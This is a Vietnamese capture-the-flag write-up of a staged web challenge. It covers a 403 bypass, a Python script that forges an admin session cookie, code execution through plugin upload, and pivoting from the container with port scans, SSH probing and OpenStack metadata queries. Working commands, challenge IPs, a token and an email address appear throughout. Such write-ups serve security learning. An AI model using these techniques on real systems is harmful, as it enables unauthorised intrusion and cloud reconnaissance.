# Writeup CTF — Let this come to all of you

> **Trạng thái tài liệu:** bản writeup kỹ thuật dựa trên toàn bộ dữ kiện/log/screenshot hiện có trong quá trình giải. Ở thời điểm đóng gói, mình đã khai thác được Stage 1, đọc được `flag.txt` giả, pivot/recon được metadata và next-server hint, nhưng **chưa xác nhận final flag thật**. Phần cuối ghi rõ hướng tiếp theo để hoàn thiện khi có thêm dữ kiện.

## 1. Tóm tắt nhanh

Challenge yêu cầu “Find one strange participant in the discord server then begin to start the challenge”. Sau chuỗi hint từ Discord, mình tìm được web target đầu tiên chạy một giao diện giả WHM/cPanel. Root path bị chặn `403 Forbidden` với hint tiếng Việt:

```text
Vòng thạch anh vuốt ve màn đêm
```

Hint này dẫn tới artist **Ayase**, từ đó bypass gate bằng `User-Agent: ayase/1.0`. Sau khi vào được WHM, bài tiếp tục có session dạng `base64(json).hmac_sha256`, cần forge role `admin` bằng key suy ra từ host:

```text
sha256("whm.ayase-internal.corp:whmtoken_v2").digest()[:32]
```

Sau khi có admin session, tính năng upload plugin `.py` cho phép RCE trong container. Đọc `/app/flag.txt` chỉ ra fake flag và fake breadcrumb sang `141.95.107.14:8443`. Sau đó mình chứng minh `8443` là decoy, `7001` chỉ trả Flask 404, còn hướng tiếp theo nhiều khả năng nằm ở metadata/internal network/Discord participant.

## 2. Bằng chứng hình ảnh

### 2.1 Challenge trên CTFd

![Challenge modal](assets/01_challenge_modal.png)

Challenge có mô tả rất ngắn: tìm một participant lạ trong Discord rồi bắt đầu challenge. Đây là clue quan trọng vì bài không chỉ là web thuần túy, mà có lớp OSINT/Discord.

### 2.2 Breadcrumb Stage 5 từ Discord

![Discord breadcrumb](assets/02_discord_stage5_breadcrumb.png)

Sau các crypto piece trước đó, Discord đưa target:

```text
Stage 5 - Web Server Challenge
Target: http://15.235.202.47:7001/
Exploit the server and read flag.txt.
(Not the real flag - a breadcrumb.)
```

Dòng “Not the real flag - a breadcrumb” phải được giữ trong đầu: mục tiêu đầu tiên chưa chắc chứa flag thật.

### 2.3 403 ban đầu và hint tiếng Việt

![403 hint](assets/03_initial_403_vietnamese_hint.png)

Root path trả:

```text
403 Forbidden

Vòng thạch anh vuốt ve màn đêm
```

Đây không phải lỗi random. Nó là một hint nghệ thuật/âm nhạc.

### 2.4 Recon endpoint ban đầu

![dirsearch](assets/04_dirsearch_health_login.png)

Dirsearch chỉ thấy:

```text
/health
/login
```

Attack surface rất nhỏ, nên không nên brute-force path quá nhiều. Phải đọc response/header/source.

### 2.5 Trang login WHM

![WHM Login](assets/05_whm_login_page.png)

Trang login có note:

```text
WHM Session Manager v3.4 — Tokens are node-bound.
```

Source HTML cho thấy form JS gửi JSON tới `/login` và set `User-Agent: ayase/1.0`.

### 2.6 Health endpoint

![Health endpoint](assets/06_health_version.png)

`/health` trả version:

```json
{"status":"ok","version":"11.109.9001.1"}
```

Header HTTP còn lộ:

```text
X-WHM-Node: whm.ayase-internal.corp
X-Powered-By: WHM Session Manager v3.4
Server: Werkzeug/3.1.8 Python/3.11.15
```

### 2.7 Hint artist/key

![Youtube/Ayase hint](assets/07_discord_youtube_hint.png)

BTC gợi ý tìm bài “Vòng Thạch Anh Vuốt Ve Màn Đêm”, artist có thể là key. Bài này dẫn đến Ayase/Yoru Naderu Menou. Từ đó thử đưa `ayase` vào header, đặc biệt là User-Agent.

### 2.8 Hint session key

![Session key hint](assets/08_discord_session_key_hint.png)

BTC tiếp tục gợi ý:

```text
Whm will use ... host.... + ":whmtoken_v2" as a session key
```

Kết hợp với header `X-WHM-Node: whm.ayase-internal.corp`, suy ra key ký session.

### 2.9 Hint “không có port 8443”

![No port 8443 hint](assets/09_no_8443_hint.png)

Sau khi đọc fake flag, server gợi ý `141.95.107.14:8443`. BTC xác nhận không có port 8443. Điều này giúp tránh sa lầy vào scan sai hướng.

### 2.10 Hint Discord participant mới

![Channel User Biography Role hint](assets/10_discord_channel_user_bio_role_hint.png)

Hint mới nhắc tới:

```text
Channel, User, Biography, Role
Parsley, Sage, Rosemary, Thyme, Lavender?
```

Bộ Parsley/Sage/Rosemary/Thyme gợi tới “Scarborough Fair”; Lavender là thành phần lạ. Đây kéo hướng giải quay lại Discord participant/profile/role/bio.

### 2.11 Token là access key của next server

![Haru access key hint](assets/11_haru_token_access_key_hint.png)

Haru xác nhận:

```text
You see the next server?
That token is the access key of next server
```

Vậy token trong fake flag không phải để submit trực tiếp, mà là access key cho chặng sau.

## 3. Recon và phát hiện ban đầu

Target đầu:

```bash
BASE="http://15.235.202.47:7001"
```

Root path:

```bash
curl -i "$BASE/"
```

Kết quả:

```text
HTTP/1.1 403 FORBIDDEN
X-WHM-Node: whm.ayase-internal.corp
X-Powered-By: WHM Session Manager v3.4

403 Forbidden

Vòng thạch anh vuốt ve màn đêm
```

Dirsearch:

```bash
dirsearch -u http://15.235.202.47:7001/
```

Kết quả đáng chú ý:

```text
200 /health
200 /login
```

Bài có ít endpoint, nên thay vì brute force dài, mình tập trung vào:

- Header lộ host nội bộ.
- Nội dung HTML của `/login`.
- Hint tiếng Việt trong 403.

## 4. Bypass lớp 403 bằng User-Agent

Login HTML có JS:

```javascript
fetch('/login', {
  method:'POST',
  headers:{'Content-Type':'application/json','User-Agent':'ayase/1.0'},
  body:JSON.stringify(Object.fromEntries(fd))
})
```

Sau khi hiểu hint “Vòng thạch anh...” dẫn tới Ayase, request hợp lệ cần:

```bash
-H "Host: whm.ayase-internal.corp"
-A "ayase/1.0"
```

Login đúng format:

```bash
curl -i -c c.txt \
  -H "Host: whm.ayase-internal.corp" \
  -A "ayase/1.0" \
  -H "Content-Type: application/json" \
  --data '{"username":"root","password":"ragnarok"}' \
  "$BASE/login"
```

Server trả cookie:

```text
Set-Cookie: whm_session=<base64_json>.<hmac>
```

Decode payload:

```bash
C=$(awk '/whm_session/{print $7}' c.txt | tail -n1)
echo "$C" | cut -d. -f1 | base64 -d 2>/dev/null
```

Ví dụ:

```json
{"user":"root","role":"user","ts":1783411092}
```

Dù login với username nào, role vẫn là `user`. Vậy phải tấn công session.

## 5. Forge admin session

Session có dạng:

```text
base64url(json).hmac_sha256
```

BTC hint rằng WHM dùng:

```text
host + ":whmtoken_v2"
```

làm session key. Từ header:

```text
X-WHM-Node: whm.ayase-internal.corp
```

suy ra key:

```python
key = hashlib.sha256(b"whm.ayase-internal.corp:whmtoken_v2").digest()[:32]
```

Script forge admin cookie:

```python
import base64, hashlib, hmac, json, time

HOST = "whm.ayase-internal.corp"
KEY = hashlib.sha256((HOST + ":whmtoken_v2").encode()).digest()[:32]

payload = {
    "user": "root",
    "role": "admin",
    "ts": int(time.time())
}

b64 = base64.urlsafe_b64encode(
    json.dumps(payload, separators=(",", ":")).encode()
).decode().rstrip("=")

sig = hmac.new(KEY, b64.encode(), hashlib.sha256).hexdigest()
print(b64 + "." + sig)
```

Sau khi set cookie forged, `/plugin/run/reader.py` chuyển từ `403 Forbidden` sang `200 executed`, chứng minh admin session hợp lệ.

## 6. Upload plugin và RCE

Form `/plugin/upload` ghi rõ:

```html
<input type="file" name="plugin" accept=".py" required>
<p>Uploaded plugins can be executed via /plugin/run/&lt;filename&gt; — requires admin session.</p>
```

Upload plugin `.py`:

```bash
cat > readflag.py <<'PY'
print(open("flag.txt", "r").read())
PY

curl -i \
  -H "Host: whm.ayase-internal.corp" \
  -A "ayase/1.0" \
  -H "Cookie: whm_session=$ADMIN" \
  -F "plugin=@readflag.py;type=text/x-python" \
  "$BASE/plugin/upload"
```

Run plugin:

```bash
curl -s \
  -H "Host: whm.ayase-internal.corp" \
  -A "ayase/1.0" \
  -H "Cookie: whm_session=$ADMIN" \
  "$BASE/plugin/run/readflag.py" | jq -r '.output'
```

Kết quả đọc được:

```text
LYKNCTF_FAKE{wh4t_d1d_y0u_3xp3ct_s3ri0usly_lykn}

Server : http://141.95.107.14:8443
Token  : s3cr3t-4cc3ss-t0k3n-x9z2
```

Đây là fake flag/breadcrumb, đúng như Discord đã cảnh báo.

## 7. Đọc source để xác nhận fake breadcrumb

Do đã có RCE, có thể đọc source `/app/app.py`:

```python
print(open("/app/app.py", "r", errors="ignore").read())
```

Đoạn source quan trọng:

```python
WHM_HOSTNAME   = os.environ.get("WHM_HOSTNAME", "whm.ayase-internal.corp")
_SESSION_KEY   = hashlib.sha256((WHM_HOSTNAME + ":whmtoken_v2").encode()).digest()[:32]

NEXT_SERVER_HOST  = os.environ.get("NEXT_SERVER_HOST",  "141.95.107.14")
NEXT_SERVER_PORT  = os.environ.get("NEXT_SERVER_PORT",  "8443")
NEXT_SERVER_TOKEN = os.environ.get("NEXT_SERVER_TOKEN", "s3cr3t-4cc3ss-t0k3n-x9z2")

FLAG_CONTENT = (
    "LYKNCTF_FAKE{wh4t_d1d_y0u_3xp3ct_s3ri0usly_lykn}

"
    f"Server : http://{NEXT_SERVER_HOST}:{NEXT_SERVER_PORT}
"
    f"Token  : {NEXT_SERVER_TOKEN}
"
)
```

Recon environment trong container cho thấy không có `NEXT_SERVER_*`, nên app dùng default hardcoded. Do đó breadcrumb này có thể là decoy.

## 8. Kiểm chứng decoy 8443 và ý nghĩa `afs3-callback`

Nmap từ Kali:

```bash
sudo nmap -Pn -sT -p 1-10000 --min-rate 3000 141.95.107.14
```

Kết quả:

```text
22/tcp   open  ssh
7001/tcp open  afs3-callback
```

`afs3-callback` không phải service thật. Đây chỉ là tên mặc định Nmap gán cho port 7001 theo database service. Khi curl vào port 7001, response thực tế là Flask/Werkzeug:

```text
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.11.15
```

Kiểm tra từ chính Stage 1 bằng plugin pivot:

```text
141.95.107.14:8443 -> closed/filtered
141.95.107.14:7001 -> OPEN nhưng HTTP 404
141.95.107.14:22   -> OPEN SSH
```

Điều này khớp với hint “There is no port 8443 at all”.

## 9. Pivot/recon từ container Stage 1

Do có RCE, mình dùng container Stage 1 như một trạm nhảy để kiểm tra mạng:

```python
import socket
s = socket.create_connection(("141.95.107.14", 22), timeout=6)
print(s.recv(200).decode(errors="ignore"))
```

Kết quả:

```text
SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.2
```

Từ Kali, thử SSH nhiều user (`ctf`, `lykn`, `ubuntu`, `admin`, `root`, `ayase`) đều trả:

```text
Permission denied (publickey).
```

Vậy Stage 2 SSH không nhận password thường, chỉ nhận public key.

## 10. Kiểm tra container escape/secrets

Plugin kiểm tra:

- `/var/run/docker.sock`
- `/run/secrets`
- `/root/.ssh`
- `/proc/self/mountinfo`
- `/proc/1/cgroup`

Kết quả:

```text
/var/run/docker.sock -> không tồn tại
/run/secrets         -> không tồn tại
/root/.ssh           -> không tồn tại
Uid: 0 trong container
Seccomp: 2
```

Tức container không có Docker socket/private key/secrets mount rõ ràng. Root chỉ là root trong container, chưa có đường escape đơn giản.

## 11. OpenStack metadata service

`/etc/resolv.conf` có:

```text
nameserver 10.1.0.2
nameserver 10.1.0.1
search openstacklocal
```

Điều này gợi ý môi trường OpenStack. Probe metadata service từ container:

```text
169.254.169.254:80
```

Các endpoint trả dữ liệu:

```text
/latest/meta-data/
/openstack/latest
/openstack/latest/meta_data.json
```

`meta_data.json` lộ public key name:

```json
{
  "public_keys": {
    "itzdenki": "ssh-ed25519 AAAAC3... itzdenki2007@gmail.com"
  },
  "hostname": "b2-15-2026-07-01-23-12",
  "project_id": "d6861388323a4ee1a9d7e221e1612508"
}
```

Điểm rút ra:

- Username/key name đáng thử: `itzdenki`.
- Metadata chỉ có public key, không có private key.
- SSH server chỉ nhận publickey, nên cần tìm private key ở nơi khác hoặc hiểu “access key” theo hướng khác.

## 12. Internal network scan

Scan `10.1.0.0/24` từ Stage 1 cho thấy ít nhất:

```text
10.1.0.48:22 OPEN SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.2
```

Đây có thể là “next server” thật trong mạng nội bộ. Cần kết hợp hint Discord mới để tìm đúng user/key/access flow.

## 13. Hint Discord mới và hướng suy luận

Hint:

```text
Channel, User, Biography, Role
Parsley, Sage, Rosemary, Thyme, Lavender?
```

Suy luận:

- Challenge ban đầu yêu cầu tìm “strange participant” trong Discord.
- “Channel, User, Biography, Role” chỉ ra nơi cần tìm: tên channel, username, bio/profile, role.
- `Parsley, Sage, Rosemary, Thyme` là bộ herb nổi tiếng trong “Scarborough Fair”.
- `Lavender` là thành phần lạ, có thể là participant/role/bio/channel khác biệt.

Hint Haru:

```text
That token is the access key of next server
```

Vậy token fake flag:

```text
s3cr3t-4cc3ss-t0k3n-x9z2
```

có thể chưa dùng đúng nơi. Nó có thể là:

- passphrase để mở private key tìm được từ participant/bio,
- access key cho endpoint chỉ xuất hiện sau khi tìm đúng channel/user/bio/role,
- secret để xác thực tới next server nội bộ, không phải HTTP header phổ thông.

## 14. Bài học pentest rút ra

### 14.1 Đừng chỉ scan path

Ban đầu attack surface rất nhỏ. Nếu chỉ dirsearch sẽ bế tắc. Header và hint ngôn ngữ tự nhiên quan trọng hơn.

### 14.2 Hint có thể là dữ liệu kỹ thuật

“Vòng thạch anh vuốt ve màn đêm” không phải text trang trí. Nó dẫn tới artist Ayase, rồi biến thành `User-Agent: ayase/1.0`.

### 14.3 Cookie signing phải đọc đúng format

Cookie `base64(json).hmac` có thể forge nếu biết key. Hint `host + ":whmtoken_v2"` cùng header `X-WHM-Node` là đủ để tạo admin session.

### 14.4 RCE không chỉ để đọc flag

Sau RCE, điều quan trọng là dùng container như trạm pivot:

- đọc source,
- đọc environment,
- scan mạng nội bộ,
- query metadata service,
- phân biệt fake breadcrumb và target thật.

### 14.5 Nmap service name không phải sự thật tuyệt đối

`afs3-callback` chỉ là nhãn mặc định cho port 7001. Banner thực tế mới quan trọng: `Werkzeug/Flask`.

### 14.6 Metadata service là nguồn thông tin cực mạnh

Trong cloud/OpenStack, `169.254.169.254` có thể lộ:

- hostname,
- project id,
- public keys,
- network data,
- user-data/vendor-data.

Đây là tư duy quan trọng khi đi từ web RCE sang cloud/internal recon.

## 15. Trạng thái hiện tại và TODO để hoàn thiện final solve

Đã hoàn thành:

- Bypass 403 bằng Ayase User-Agent.
- Forge admin session.
- Upload plugin và RCE.
- Đọc source `/app/app.py`.
- Xác nhận `/app/flag.txt` là fake breadcrumb.
- Chứng minh `8443` là decoy.
- Pivot từ container để kiểm tra public/internal network.
- Query OpenStack metadata.
- Xác định SSH publickey-only và key name `itzdenki`.
- Nhận hint mới về Discord participant và token là access key.

Chưa hoàn thành:

- Chưa tìm ra final flag thật.
- Chưa xác định chính xác cách dùng token `s3cr3t-4cc3ss-t0k3n-x9z2` với next server.
- Cần tiếp tục điều tra Discord: Channel/User/Biography/Role với bộ Parsley/Sage/Rosemary/Thyme/Lavender.

Câu hỏi/hướng hỏi BTC hợp lý:

```text
Em đã RCE được Stage 1, đọc được fake flag, xác nhận 8443 là decoy, query được OpenStack metadata và thấy SSH publickey-only. Token trong fake flag được xác nhận là access key của next server. Em nên tìm access key usage ở Discord participant theo Channel/User/Bio/Role đúng không?
```

## 16. Appendix lệnh chính

Xem thêm file:

```text
appendix/commands.md
logs/latest_terminal_log.txt
```
